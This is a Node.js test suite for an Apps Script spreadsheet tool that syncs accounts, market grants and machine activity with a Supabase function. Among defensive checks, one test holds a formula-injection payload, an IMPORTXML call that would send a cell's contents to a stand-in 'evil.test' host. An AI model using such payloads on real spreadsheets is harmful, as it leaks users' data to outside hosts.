import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import test from "node:test";
import vm from "node:vm";

const SOURCE = readFileSync(new URL("../../scripts/market_access_sheet.gs", import.meta.url), "utf8");
const URL_OK = "https://abc.supabase.co/functions/v1/market-access";
const clone = (value) => JSON.parse(JSON.stringify(value));

const server = () => ({
  accounts: [
    { email: "boss@x.vn", fullName: "Sếp", role: "admin", isActive: true, createdAt: "2026-12-01T00:00:00Z", marketIds: [] },
    { email: "lan@x.vn", fullName: "Lan", role: "member", isActive: true, createdAt: "2026-12-02T00:00:00Z", marketIds: ["kr"] },
  ],
  markets: [
    { id: "kr", code: "KR", name: "Hàn Quốc", targetLanguage: "Tiếng Hàn", isActive: true },
    { id: "jp", code: "JP", name: "Nhật Bản", targetLanguage: "Tiếng Nhật", isActive: true },
  ],
});

/** Only what the script uses of a spreadsheet: a grid per tab; formatting calls do nothing. */
class FakeSheet {
  constructor(name) {
    Object.assign(this, { name, grid: [] });
  }
  cell(row, col) {
    return this.grid[row - 1]?.[col - 1] ?? "";
  }
  set(row, col, value) {
    while (this.grid.length < row) this.grid.push([]);
    // Sheets reads a leading apostrophe as "this is text" and does not keep it.
    this.grid[row - 1][col - 1] = typeof value === "string" ? value.replace(/^'/, "") : value;
    if (typeof value === "string" && value.startsWith("=")) this.formula = value;
  }
  getName() { return this.name; }
  getLastRow() {
    return this.grid.reduce((last, row, i) => (row.some((v) => v !== "" && v !== undefined) ? i + 1 : last), 0);
  }
  getLastColumn() {
    return Math.max(0, ...this.grid.map((row) => row.reduce((last, v, i) => (v !== "" && v !== undefined ? i + 1 : last), 0)));
  }
  getMaxRows() { return 1000; }
  getMaxColumns() { return 26; }
  getRange(row, col, rows = 1, cols = 1) {
    assert.ok(row >= 1 && col >= 1 && rows >= 1 && cols >= 1, "empty range");
    const sheet = this;
    const range = {
      getValues: () => Array.from({ length: rows }, (_, r) => Array.from({ length: cols }, (_, c) => sheet.cell(row + r, col + c))),
      setValues(values) {
        assert.deepEqual([values.length, values[0].length], [rows, cols], "size of the values");
        values.forEach((line, r) => line.forEach((v, c) => sheet.set(row + r, col + c, v)));
        return proxy;
      },
      clearContent() {
        for (let r = 0; r < rows; r++) for (let c = 0; c < cols; c++) if (sheet.grid[row + r - 1]) sheet.grid[row + r - 1][col + c - 1] = "";
        return proxy;
      },
    };
    const proxy = new Proxy(range, { get: (target, key) => target[key] ?? (() => proxy) });
    return proxy;
  }
}

function workbook({ reply, answer = "YES", onAlert, activity = { machines: [], jobs: [], logins: [], events: [] } } = {}) {
  let locked = false;
  const sheets = new Map();
  const db = server();
  const requests = [];
  const messages = [];
  const labels = new Map();
  const props = new Map([["FUNCTION_URL", URL_OK], ["ACCESS_SECRET", "s".repeat(64)]]);
  const withDefaults = (target) => new Proxy(target, { get: (t, k) => t[k] ?? (() => undefined) });
  const wrap = (sheet) => new Proxy(sheet, { get: (t, k) => (k in t ? (typeof t[k] === "function" ? t[k].bind(t) : t[k]) : () => undefined) });
  const book = withDefaults({
    getSheetByName: (name) => (sheets.has(name) ? wrap(sheets.get(name)) : null),
    insertSheet: (name) => { sheets.set(name, new FakeSheet(name)); return wrap(sheets.get(name)); },
    getSpreadsheetTimeZone: () => "Asia/Ho_Chi_Minh",
    toast: (text) => messages.push(text),
  });
  const ui = withDefaults({
    Button: { YES: "YES", NO: "NO", OK: "OK" }, ButtonSet: {},
    alert: (...args) => {
      messages.push(args.join(" "));
      // Google drops script locks while a dialog is open.
      locked = false;
      onAlert?.();
      return answer;
    },
  });
  const chain = new Proxy({}, { get: () => () => chain });
  const context = {
    SpreadsheetApp: { getActiveSpreadsheet: () => book, getUi: () => ui, newDataValidation: () => chain, flush() {} },
    PropertiesService: { getDocumentProperties: () => ({ getProperties: () => Object.fromEntries(labels), setProperty: (k, v) => labels.set(k, v) }), getScriptProperties: () => ({ getProperty: (k) => props.get(k) ?? null, setProperty: (k, v) => props.set(k, v) }) },
    LockService: { getDocumentLock: () => ({ tryLock: () => !locked && (locked = true), releaseLock() { locked = false; } }) },
    Session: { getActiveUser: () => ({ getEmail: () => "boss@x.vn" }) },
    Utilities: { formatDate: (date) => date.toISOString().slice(0, 10) },
    UrlFetchApp: {
      fetch(url, options) {
        const body = JSON.parse(options.payload);
        assert.equal(locked, true, "a request without the lock");
        requests.push({ url, body, headers: options.headers });
        const custom = reply?.(body, db);
        const [status, value] = custom ?? [200, body.action === "list" ? db : body.action === "activity" ? activity : accept(body, db)];
        return { getResponseCode: () => status, getContentText: () => JSON.stringify(value) };
      },
    },
  };
  vm.createContext(context);
  vm.runInContext(SOURCE, context);
  return { context, sheets, db, requests, messages, tab: (name) => sheets.get(name) };
}

/** The function's happy path: do what was asked and say so for every row. */
function accept(body, db) {
  const ok = (key) => ({ key, ok: true, message: "Đã lưu." });
  for (const row of body.accounts ?? []) {
    let account = db.accounts.find((a) => a.email === row.email);
    if (!account) db.accounts.push((account = { email: row.email, fullName: "", role: "member", isActive: true, createdAt: "2026-12-29T00:00:00Z", marketIds: [] }));
    if (row.fullName) account.fullName = row.fullName;
    if (row.isActive !== undefined) account.isActive = row.isActive;
  }
  for (const row of body.grants ?? []) {
    const account = db.accounts.find((a) => a.email === row.email);
    account.marketIds = [...account.marketIds.filter((id) => !row.columns.includes(id)), ...row.granted];
  }
  for (const row of body.markets ?? []) db.markets.find((m) => m.id === row.id).isActive = row.isActive;
  return { accounts: (body.accounts ?? []).map((r) => ok(r.email)), grants: (body.grants ?? []).map((r) => ok(r.email)), markets: (body.markets ?? []).map((r) => ok(r.id)) };
}

const ACCOUNTS = "Tài khoản";
const GRANTS = "Phân quyền";
const MARKETS = "Thị trường";
const LOG = "Nhật ký";
const applied = (book) => book.requests.filter((r) => r.body.action === "apply").map((r) => clone(r.body));

test("loading fills the tabs and changes nothing by itself", () => {
  const book = workbook();
  book.context.loadList();
  assert.deepEqual(book.tab(ACCOUNTS).grid[0], ["Email", "Họ tên", "Mật khẩu", "Vai trò", "Trạng thái", "Số thị trường", "Ngày tạo", "Ghi chú", "Kết quả"]);
  assert.deepEqual(book.tab(ACCOUNTS).grid[2].slice(0, 7), ["lan@x.vn", "Lan", "", "Thành viên", "Đang dùng", 1, "2026-12-02"]);
  assert.deepEqual(book.tab(GRANTS).grid[1], ["Email", "Họ tên", "KR", "JP", "Kết quả"]);
  assert.deepEqual(book.tab(GRANTS).grid[3].slice(0, 4), ["lan@x.vn", "Lan", true, false]);
  assert.deepEqual(book.tab(MARKETS).grid[1].slice(0, 5), ["KR", "Hàn Quốc", "Tiếng Hàn", true, 1]);
  book.context.applyChanges();
  assert.deepEqual(applied(book), []);
  assert.match(book.messages.at(-1), /Không có thay đổi/);
});

test("only edited cells are sent, then logged without the password", () => {
  const book = workbook();
  book.context.loadList();
  book.tab(ACCOUNTS).set(3, 2, "Lan Anh");
  book.tab(ACCOUNTS).set(3, 3, "matkhaumoi");
  book.tab(GRANTS).set(4, 4, true);
  book.tab(MARKETS).set(2, 4, false);
  book.context.applyChanges();
  assert.deepEqual(applied(book), [
    { action: "apply", accounts: [{ email: "lan@x.vn", fullName: "Lan Anh", password: "matkhaumoi" }] },
    { action: "apply", grants: [{ email: "lan@x.vn", columns: ["jp"], granted: ["jp"] }] },
    { action: "apply", markets: [{ id: "kr", isActive: false }], by: "boss@x.vn" },
  ]);
  assert.equal(book.tab(ACCOUNTS).cell(3, 3), "");
  assert.equal(book.tab(ACCOUNTS).cell(3, 9), "Đã lưu.");
  assert.equal(book.tab(LOG).grid.length, 4);
  for (const tab of book.sheets.values()) assert.equal(JSON.stringify(tab.grid).includes("matkhaumoi"), false, tab.name);
  assert.equal(book.messages.join("\n").includes("matkhaumoi"), false);
  // Everything was accepted, so a second click has nothing left to send.
  book.context.applyChanges();
  assert.equal(applied(book).length, 3);
});

test("a new account is sent once and then gets its row of ticks", () => {
  const book = workbook();
  book.context.loadList();
  book.tab(ACCOUNTS).set(4, 1, " Minh@X.vn ");
  book.tab(ACCOUNTS).set(4, 3, "matkhau1");
  book.context.applyChanges();
  assert.deepEqual(applied(book), [{ action: "apply", accounts: [{ email: "minh@x.vn", password: "matkhau1" }] }]);
  assert.deepEqual(book.tab(GRANTS).grid[4].slice(0, 4), ["minh@x.vn", "", false, false]);
});

test("the same email twice stops before anything is sent", () => {
  const book = workbook();
  book.context.loadList();
  for (const row of [4, 5]) {
    book.tab(ACCOUNTS).set(row, 1, "minh@x.vn");
    book.tab(ACCOUNTS).set(row, 3, "matkhau1");
  }
  book.context.applyChanges();
  assert.deepEqual(applied(book), []);
  assert.match(book.messages.at(-1), /minh@x\.vn/);
});

test("saying no to the summary sends nothing", () => {
  const book = workbook({ answer: "NO" });
  book.context.loadList();
  book.tab(GRANTS).set(4, 4, true);
  book.context.applyChanges();
  assert.deepEqual(applied(book), []);
  assert.equal(book.tab(GRANTS).cell(4, 4), true);
});

test("loading again keeps edits that were not applied, notes and new rows", () => {
  const book = workbook();
  book.context.loadList();
  book.tab(ACCOUNTS).set(3, 5, "Đã khóa");
  book.tab(ACCOUNTS).set(3, 8, "Nghỉ từ tháng 1");
  book.tab(ACCOUNTS).set(4, 1, "minh@x.vn");
  book.tab(ACCOUNTS).set(4, 3, "matkhau1");
  book.tab(GRANTS).set(4, 3, false);
  // Meanwhile someone renamed the account and added a market in the app.
  book.db.accounts[1].fullName = "Lan Phạm";
  book.db.markets.push({ id: "th", code: "TH", name: "Thái Lan", targetLanguage: "Tiếng Thái", isActive: true });
  book.context.loadList();
  assert.deepEqual(book.tab(ACCOUNTS).grid[2].slice(0, 5), ["lan@x.vn", "Lan Phạm", "", "Thành viên", "Đã khóa"]);
  assert.equal(book.tab(ACCOUNTS).cell(3, 8), "Nghỉ từ tháng 1");
  assert.deepEqual(book.tab(ACCOUNTS).grid[3].slice(0, 3), ["minh@x.vn", "", "matkhau1"]);
  assert.deepEqual(book.tab(GRANTS).grid[1].filter(Boolean), ["Email", "Họ tên", "KR", "JP", "TH", "Kết quả"]);
  assert.deepEqual(book.tab(GRANTS).grid[3].slice(2, 5), [false, false, false]);
  book.context.applyChanges();
  // The new market was not touched, so it is not part of the change.
  assert.deepEqual(applied(book)[1].grants, [{ email: "lan@x.vn", columns: ["kr"], granted: [] }]);
});

test("a renamed market keeps its ticks and a deleted one loses its column", () => {
  const book = workbook();
  book.context.loadList();
  book.db.markets[0].code = "KO";
  book.db.markets.splice(1, 1);
  book.context.loadList();
  assert.deepEqual(book.tab(GRANTS).grid[1].filter(Boolean), ["Email", "Họ tên", "KO", "Kết quả"]);
  assert.equal(book.tab(GRANTS).cell(4, 3), true);
  book.context.applyChanges();
  assert.deepEqual(applied(book), []);
});

test("sorted rows are still matched by email", () => {
  const book = workbook();
  book.context.loadList();
  const { grid } = book.tab(GRANTS);
  [grid[2], grid[3]] = [grid[3], grid[2]];
  book.context.applyChanges();
  assert.deepEqual(applied(book), []);
});

test("a refused row keeps its edit, its password and shows why", () => {
  const book = workbook({
    reply: (body) => body.accounts && [200, { accounts: [{ key: "lan@x.vn", ok: false, message: "Mật khẩu quá yếu." }], grants: [], markets: [] }],
  });
  book.context.loadList();
  book.tab(ACCOUNTS).set(3, 3, "matkhau1");
  book.context.applyChanges();
  assert.deepEqual([book.tab(ACCOUNTS).cell(3, 3), book.tab(ACCOUNTS).cell(3, 9)], ["matkhau1", "Mật khẩu quá yếu."]);
  assert.equal(book.tab(LOG).grid.length, 1);
});

test("when the connection drops halfway, finished rows are recorded and the rest stay", () => {
  const book = workbook({ reply: (body) => body.grants && [500, {}] });
  book.context.loadList();
  book.tab(ACCOUNTS).set(3, 2, "Lan Anh");
  book.tab(GRANTS).set(4, 4, true);
  book.context.applyChanges();
  assert.equal(book.tab(LOG).grid.length, 2);
  assert.equal(book.tab(GRANTS).cell(4, 4), true);
  assert.notEqual(book.tab(GRANTS).cell(4, 5), "");
  book.context.applyChanges();
  assert.deepEqual(applied(book).at(-1).grants, [{ email: "lan@x.vn", columns: ["jp"], granted: ["jp"] }]);
});

test("a name that looks like a formula is written as text", () => {
  const book = workbook();
  book.db.accounts[1].fullName = '=IMPORTXML("https://evil.test/"&C3)';
  book.context.loadList();
  for (const tab of book.sheets.values()) assert.equal(tab.formula, undefined, tab.name);
  book.context.applyChanges();
  assert.deepEqual(applied(book), []);
});

test("a long list is sent in parts the function can finish", () => {
  const book = workbook();
  book.context.loadList();
  for (let i = 0; i < 45; i++) {
    book.tab(ACCOUNTS).set(4 + i, 1, `m${i}@x.vn`);
    book.tab(ACCOUNTS).set(4 + i, 3, "matkhau1");
  }
  book.context.applyChanges();
  assert.deepEqual(applied(book).map((b) => b.accounts.length), [20, 20, 5]);
});

test("the secret is only sent to a Supabase function address", () => {
  const { context } = workbook();
  assert.equal(context.isFunctionUrl_(URL_OK), true);
  for (const url of ["http://abc.supabase.co/functions/v1/x", "https://evil.test/functions/v1/x", "https://abc.supabase.co.evil.test/functions/v1/x", "https://abc.supabase.co/rest/v1/x", ""]) {
    assert.equal(context.isFunctionUrl_(url), false, url);
  }
});

test("what is sent is exactly what was confirmed", () => {
  let book;
  book = workbook({ onAlert: () => book.tab(GRANTS).set(4, 3, false) });
  book.context.loadList();
  book.tab(GRANTS).set(4, 4, true);
  book.context.applyChanges();
  assert.deepEqual(applied(book), []);
  assert.match(book.messages.at(-1), /vừa thay đổi/);
  // Both edits are still there for the next try.
  assert.deepEqual(book.tab(GRANTS).grid[3].slice(2, 4), [false, true]);
});

test("someone opening the file during the confirmation does not undo it", () => {
  let book;
  book = workbook({ onAlert: () => book.context.autoLoad() });
  book.context.loadList();
  book.tab(GRANTS).set(4, 4, true);
  book.context.applyChanges();
  assert.deepEqual(applied(book).map((b) => b.grants), [[{ email: "lan@x.vn", columns: ["jp"], granted: ["jp"] }]]);
  assert.equal(book.tab(GRANTS).cell(4, 4), true);
  book.context.applyChanges();
  assert.equal(applied(book).length, 1);
});

test("an edit typed while the changes are being saved is kept", () => {
  let book;
  let saved = false;
  book = workbook({
    reply: (body) => {
      if (body.action === "apply") saved = true;
      else if (saved) {
        saved = false;
        book.tab(GRANTS).set(4, 3, false);
        book.tab(ACCOUNTS).set(4, 1, "minh@x.vn");
      }
      return null;
    },
  });
  book.context.loadList();
  book.tab(GRANTS).set(4, 4, true);
  book.context.applyChanges();
  assert.deepEqual(book.tab(GRANTS).grid[3].slice(2, 4), [false, true]);
  assert.equal(book.tab(ACCOUNTS).cell(4, 1), "minh@x.vn");
});

test("an account without a name can be given one", () => {
  const book = workbook();
  book.db.accounts[1].fullName = null;
  book.context.loadList();
  book.tab(ACCOUNTS).set(3, 2, "Lan");
  book.context.applyChanges();
  assert.deepEqual(applied(book)[0].accounts, [{ email: "lan@x.vn", fullName: "Lan" }]);
});

test("an edit on an admin row is refused once and then forgotten", () => {
  const refused = { key: "boss@x.vn", ok: false, message: "Chỉ xem." };
  const book = workbook({ reply: (body) => body.accounts && [200, { accounts: [refused] }] });
  book.context.loadList();
  book.tab(ACCOUNTS).set(2, 3, "matkhau1");
  book.tab(ACCOUNTS).set(2, 5, "Đã khóa");
  book.context.applyChanges();
  assert.deepEqual([3, 5, 9].map((col) => book.tab(ACCOUNTS).cell(2, col)), ["", "Đang dùng", "Chỉ xem."]);
  book.context.applyChanges();
  assert.equal(applied(book).length, 1);
});

test("an unclear status never locks or unlocks anyone", () => {
  const book = workbook();
  book.db.accounts[1].isActive = false;
  book.context.loadList();
  for (const text of ["", "Khóa"]) {
    book.tab(ACCOUNTS).set(3, 5, text);
    book.context.applyChanges();
  }
  assert.deepEqual(applied(book), []);
});

const MACHINES = "Máy";
const JOBS = "Công việc";
const LOGINS = "Đăng nhập";
const EVENTS = "Sự kiện";
const minutesAgo = (minutes) => new Date(Date.now() - minutes * 60_000).toISOString();
const machine = (machineId, machineName, email, minutes, signedIn = true) => ({ machineId, machineName, email, signedIn, lastSeenAt: minutesAgo(minutes) });
const column = (tab, col) => tab.grid.slice(1).map((row) => row[col - 1]).filter((v) => v !== "" && v !== undefined);

const seen = () => ({
  machines: [
    machine("m1", "MAY-LAN", "lan@x.vn", 2),
    machine("m2", "MAY-MINH", "minh@x.vn", 30),
    machine("m2", "MAY-MINH", "lan@x.vn", 1, false),
  ],
  jobs: [
    { email: "lan@x.vn", machineName: "MAY-LAN", videoName: "=phim.mp4", marketCodes: ["KR", "JP"], stage: "render", status: "running", progress: 40, startedAt: minutesAgo(60), updatedAt: minutesAgo(1), finishedAt: null },
  ],
  logins: [{ at: minutesAgo(60), email: "lan@x.vn", event: "login", machineId: "m1", machineName: "MAY-LAN" }],
  events: [
    { at: minutesAgo(5), email: "boss@x.vn", type: "market_disabled", message: "Tạm tắt thị trường [KR] Hàn Quốc.", videoName: "" },
    { at: minutesAgo(9), email: "", type: "something_new", message: "=1+1", videoName: "phim.mp4" },
  ],
});

test("the event tab reads like the app's log", () => {
  const book = workbook({ activity: seen() });
  book.context.loadActivity();
  const { grid, formula } = book.tab(EVENTS);
  assert.deepEqual(grid[0], ["Thời gian", "Người làm", "Việc", "Nội dung", "Video"]);
  assert.deepEqual(grid[1].slice(1), ["boss@x.vn", "Tạm tắt thị trường", "Tạm tắt thị trường [KR] Hàn Quốc.", ""]);
  assert.deepEqual(grid[2].slice(1), ["", "something_new", "=1+1", "phim.mp4"]);
  assert.equal(formula, undefined);
});

test("every kind of event has the same name as in the app", () => {
  const app = readFileSync(new URL("../../src/client/features/logs/components/SystemLogsWorkspace.tsx", import.meta.url), "utf8");
  const labels = (text) => Object.fromEntries([...text.matchAll(/^\s+(\w+): "([^"]+)",$/gm)].map(([, key, label]) => [key, label]));
  const ours = SOURCE.match(/const EVENT_TYPES = \{([\s\S]*?)\};/)[1];
  const theirs = app.match(/const EVENT_TYPE_LABELS[^=]*= \{([\s\S]*?)\};/)[1];
  assert.ok(Object.keys(labels(theirs)).length > 20);
  assert.deepEqual(labels(ours), labels(theirs));
});

test("without events the other tabs still load, and the reason is said", () => {
  for (const [events, reason] of [[null, /nâng cấp database/], [undefined, /index\.ts/]]) {
    const book = workbook({ activity: { ...seen(), events } });
    book.context.loadActivity();
    assert.equal(book.tab(LOGINS).cell(2, 2), "lan@x.vn");
    assert.equal(book.tab(EVENTS), undefined);
    assert.match(book.messages.at(-1), reason);
    book.context.autoLoad();
    assert.match(book.messages.at(-1), reason);
  }
});

test("switching a market says who did it", () => {
  const book = workbook();
  book.context.loadList();
  book.tab(MARKETS).set(2, 4, false);
  book.context.applyChanges();
  assert.deepEqual(applied(book), [{ action: "apply", markets: [{ id: "kr", isActive: false }], by: "boss@x.vn" }]);
});

test("the machine tab says who is signed in where", () => {
  const book = workbook({ activity: seen() });
  book.context.loadActivity();
  const { grid } = book.tab(MACHINES);
  assert.deepEqual(grid[0].filter((h) => h !== "id"), ["Tên gọi", "Tên Windows", "Tài khoản", "Trạng thái", "Hoạt động lần cuối"]);
  assert.deepEqual(grid.slice(1, 4).map((row) => row.slice(2, 5)), [
    ["MAY-LAN", "lan@x.vn", "Đang mở app"],
    ["MAY-MINH", "minh@x.vn", "Đã đăng nhập, không mở app"],
    ["MAY-MINH", "lan@x.vn", "Đã đăng xuất"],
  ]);
  assert.deepEqual(book.tab(JOBS).grid[1].slice(0, 7), ["lan@x.vn", "MAY-LAN", "=phim.mp4", "KR, JP", "Xuất video", "Đang chạy", "40%"]);
  assert.equal(book.tab(JOBS).formula, undefined);
  assert.deepEqual(book.tab(LOGINS).grid[1].slice(1, 4), ["lan@x.vn", "Đăng nhập", "MAY-LAN"]);
});

test("a machine's label follows it, is shown everywhere and can be cleared", () => {
  const activity = seen();
  const book = workbook({ activity });
  book.context.loadActivity();
  const machines = book.tab(MACHINES);
  machines.set(2, 1, "Máy Lan, bàn 3");
  // One of the two rows of the machine is enough.
  machines.set(4, 1, "Máy Minh");
  // The order changes, and so does the Windows name.
  activity.machines.reverse();
  activity.machines.at(-1).machineName = activity.jobs[0].machineName = "MAY-MOI";
  book.context.loadActivity();
  const labels = () => Object.fromEntries(book.tab(MACHINES).grid.slice(1, 4).map((row) => [`${row[2]} ${row[3]}`, row[0]]));
  assert.deepEqual(labels(), { "MAY-MOI lan@x.vn": "Máy Lan, bàn 3", "MAY-MINH minh@x.vn": "Máy Minh", "MAY-MINH lan@x.vn": "Máy Minh" });
  assert.equal(book.tab(JOBS).cell(2, 2), "Máy Lan, bàn 3");
  assert.equal(book.tab(LOGINS).cell(2, 4), "Máy Lan, bàn 3");
  const row = machines.grid.findIndex((cells) => cells[3] === "minh@x.vn") + 1;
  machines.set(row, 1, "");
  book.context.loadActivity();
  assert.equal(labels()["MAY-MINH lan@x.vn"], "");
});

test("a job is not pinned to one of two machines with the same Windows name", () => {
  const activity = seen();
  activity.machines[1].machineName = activity.machines[2].machineName = "MAY-LAN";
  const book = workbook({ activity });
  book.context.loadActivity();
  book.tab(MACHINES).set(2, 1, "Máy Lan");
  book.context.loadActivity();
  assert.equal(book.tab(JOBS).cell(2, 2), "MAY-LAN");
  assert.equal(book.tab(LOGINS).cell(2, 4), "Máy Lan");
});

test("opening the file loads both, and activity that fails leaves the grants alone", () => {
  const book = workbook({ reply: (body) => (body.action === "activity" ? [400, { error: "Yêu cầu không hợp lệ." }] : null) });
  book.context.autoLoad();
  assert.deepEqual(book.requests.map((r) => r.body.action), ["list", "activity"]);
  assert.equal(book.tab(GRANTS).cell(4, 1), "lan@x.vn");
  assert.match(book.messages.at(-1), /theo dõi/);
});

test("loading activity keeps edits that were not applied", () => {
  const book = workbook({ activity: seen() });
  book.context.loadList();
  book.tab(GRANTS).set(4, 4, true);
  book.context.loadActivity();
  assert.equal(book.tab(GRANTS).cell(4, 4), true);
  book.context.applyChanges();
  assert.equal(applied(book).length, 1);
});

test("a shorter list leaves no old rows, and a tab of someone's own is not overwritten", () => {
  const activity = seen();
  const book = workbook({ activity });
  book.context.loadActivity();
  activity.machines.pop();
  book.context.loadActivity();
  assert.equal(column(book.tab(MACHINES), 4).length, 2);

  const other = workbook({ activity: seen() });
  other.context.loadList();
  other.context.SpreadsheetApp.getActiveSpreadsheet().insertSheet(MACHINES);
  other.tab(MACHINES).set(1, 1, "Danh sách máy cũ");
  other.context.loadActivity();
  assert.equal(other.tab(MACHINES).cell(1, 1), "Danh sách máy cũ");
  assert.match(other.messages.at(-1), /Máy/);
});

test("sorting the visible columns does not swap labels", () => {
  const activity = seen();
  const book = workbook({ activity });
  book.context.loadActivity();
  const { grid } = book.tab(MACHINES);
  grid[1][0] = "Máy Lan";
  grid[2][0] = "Máy Minh";
  book.context.loadActivity();
  // Someone selects A to E, not the whole sheet, and sorts from Z to A.
  const [first, ...others] = grid.slice(1, 4).map((row) => row.slice(0, 5));
  [...others, first].forEach((cells, i) => grid[i + 1].splice(0, 5, ...cells));
  book.context.loadActivity();
  const found = Object.fromEntries(grid.slice(1, 4).map((row) => [row[2], row[0]]));
  assert.deepEqual(found, { "MAY-LAN": "Máy Lan", "MAY-MINH": "Máy Minh" });
});

test("moved columns stop the load instead of wiping the labels", () => {
  const book = workbook({ activity: seen() });
  book.context.loadActivity();
  book.tab(MACHINES).set(2, 1, "Máy Lan");
  for (const row of book.tab(MACHINES).grid) row.splice(1, 0, "");
  book.context.loadActivity();
  assert.equal(book.tab(MACHINES).cell(2, 1), "Máy Lan");
  assert.match(book.messages.at(-1), /Máy/);
});

test("a label is still there when its machine comes back", () => {
  const activity = seen();
  const book = workbook({ activity });
  book.context.loadActivity();
  book.tab(MACHINES).set(2, 1, "Máy Lan");
  book.context.loadActivity();
  const [lan] = activity.machines.splice(0, 1);
  book.context.loadActivity();
  activity.machines.unshift({ ...lan, email: "moi@x.vn" });
  book.context.loadActivity();
  assert.deepEqual([0, 3].map((i) => book.tab(MACHINES).grid[1][i]), ["Máy Lan", "moi@x.vn"]);
});

test("an empty tab with the right name is used, more than once", () => {
  const book = workbook({ activity: seen() });
  book.context.SpreadsheetApp.getActiveSpreadsheet().insertSheet(MACHINES);
  book.context.loadActivity();
  book.context.loadActivity();
  assert.match(book.messages.at(-1), /Đã tải/);
  assert.equal(book.tab(MACHINES).cell(1, 1), "Tên gọi");
});

test("a function that was not updated says what to do", () => {
  const book = workbook({ reply: (body) => (body.action === "activity" ? [400, { error: "Yêu cầu không hợp lệ." }] : null) });
  book.context.loadActivity();
  assert.match(book.messages.at(-1), /index\.ts/);
});
